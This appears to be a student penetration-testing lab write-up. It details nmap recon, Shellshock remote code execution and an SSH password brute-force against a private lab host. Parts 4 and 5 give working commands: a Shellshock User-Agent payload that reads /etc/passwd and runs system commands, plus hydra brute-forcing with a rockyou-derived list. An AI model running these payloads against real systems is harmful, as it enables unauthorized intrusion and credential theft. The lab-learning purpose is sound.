## Part 1 - Active Recon
For Active Recon, we are first going to do a scan of the top 100 ports from the host using this command:

`sudo nmap 10.0.5.23 --top-ports 100`

![image](https://github.com/seabar24/SEC-335/assets/71162295/2342574f-b804-4bcd-bcc8-898cbfab4c88)

We see that there are two open ports from cupcake and we will be using these to scan for more verbose information on cupcake knowing they are open. Use the following command:

`sudo nmap 10.0.5.23 -p 22,83 -A`

From this scan, we were able to see the services running on those ports, the versions and OS of cupcake, as well as the kernel being used.

## Part 2 Dealing with Targets and Scans

Next, we are going to make a way to export the nmap scans into a more readable format. First install the following:

### Installing nmaptocsv
```
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv
```    
### Exporting Nmap Scan
This demo video explains how to export the nmap scan into a Google Sheets file. This will make the information from the scan more readable.

- [Demo Video](https://drive.google.com/file/d/1KbtF767jcQyxHQ86xMZLfo7HRqTY8898/view)

## Part 3 Vulnerability Detection

    For this part we just looked more into what those nmap scans showed up what application and version these ports were running and known vulnerabilities to these ports. We found shell shock vulnerabilitie where we can run commands through this system without actually being in the system.

## Part 4 Remote Code Execution Vulnerability

*Now using shellshock we are going to try and extract multiple things

    whoami
        sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23
    major and minor realse of the kernel
        sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23
    This technique exposes the OS release
        curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status
    Now based off of that we need to get the following using the same commands
        The Contents of /etc/passwd
            curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd-' bash -s :'' http://10.0.5.23/cgi-bin/status
        The Code behind the status cgi
            curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /var/www/cgi-bin/status' bash -s :'' http://10.0.5.23/cgi-bin/status
        The results of running ifconfig
            curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://10.0.5.23/cgi-bin/status

## Part 5 - The Foothold

    We found a user in our /etc/passwd shell-schock named "samwise" and that who is we are going to target
    From here we want to use zcat command to make a list of possible passwords
        zcat /usr/share/wordlists/rockyou.txt.gz| grep -i samwise >> listofpasswords.txt
    Now we are ready for the brute attack using hyrda
        sudo hydra -l samwise -P listofpasswords.txt 10.0.5.23 -t 4 ssh
        If this worked you will see login and password of the target
    After this we have to install kali tweaks to be able to ssh into samwise system
        sudo apt-get kali tweaks
        Kali-tweaks -h
        from here you want to go to hardening
        Once in here you need to star SSH Client in the GUI
    Now we can ssh into the target system using login@hostname then type the password that we cracked.
    From here as part of the assignment to prove we were there we just had to cat user-flag.txt which proves we are in the system.

## Part 6 - Root Compromise
## cQuestions